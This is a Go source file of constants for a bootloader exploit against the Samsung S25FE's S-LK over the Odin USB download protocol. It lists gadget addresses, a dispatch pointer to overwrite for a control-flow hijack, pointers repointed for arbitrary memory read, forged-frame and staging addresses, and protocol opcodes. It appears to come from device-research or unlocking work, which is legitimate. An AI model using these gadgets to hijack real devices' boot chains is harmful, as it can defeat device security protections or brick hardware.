// SPDX-License-Identifier: GPL-2.0-only
// Copyright (C) 2026 Ivaylo Ivanov <ivo.ivanov.ivanov1@gmail.com>
//
// specifics for S25FE's s-lk loaded at 0xf4800000
// AFAICT S24FE's S-lk differs quite a bit (particularly in regards to a/b
// so probably will need slight modifications

package main

// every gadget address below was located in the stock lk.bin and is only
// valid for that exact bootloader build (bit 4, INS fw)
const (
	usbVendor  = 0x04e8
	usbProduct = 0x685d
	usbIface   = 1
	usbEpOut   = 0x01
	usbEpIn    = 0x81
)

// download-protocol transfer tuning thing
const (
	outBase	= 0xc8000000

	bigBlock	= 0x100000
	bigBegin	= 0x2100000
	cpdnThreshold	= 0x2000000
	walkStep	= 0x100000
)

// scratch dram used while staging the exploit. identity mapped
const (
	payloadBase = outBase    // staged payload lands here
	ctxAddr     = 0xe0000000 // forged CONTEXT_RESTORE frame
	mmuoffStack = 0xe0010000 // forged stack for the ldp/br reload gadget
)

// LK gadgets and data pointers used by the control-flow hijack
const (
	replyErrPtr = 0xf4f2676e // error-reply buffer pointer; becomes x0 at the hijack
	replyDispat = 0xf4c738a0 // error-reply dispatch fn-ptr (_DAT_0x8a0) we overwrite

	pitPtr      = 0xf4f2675e // v3_priv.pit (6-byte packed) -> repoint for arbitrary read
	commandMode = 0xf4f2672a // v3_priv.command_mode word; 1 == GET (upload) mode

	ctxRestore  = 0xf49448e0 // mov sp,x0; load ELR/SPSR from [x0+0x100]; restore x0..x30; eret
	cleanDcache = 0xf4828a14 // set/way clean of all dcache levels; returns via x15(=x30)
	mmuDisable  = 0xf4828eec // clear SCTLR_EL1.M|.C; isb; plain ret (x30 unauthenticated)
	ldpBrX2     = 0xf480c8b8 // ldp x29,x30,[sp],#0x20 ; br x2 (reload x30 from stack, jump x2)
)

// spsrEl1hMasked selects EL1h with all of DAIF masked, so no interrupt can
// fire into stale vectors between CONTEXT_RESTORE's eret and the payload.
const spsrEl1hMasked = 0x3c5

// odin request opcodes used here. reply is 8-byte [echoed-op, ret] pair.
const (
	opSession  = 100
	opPit      = 101
	opXmit     = 102
	subTrigger = 9
)
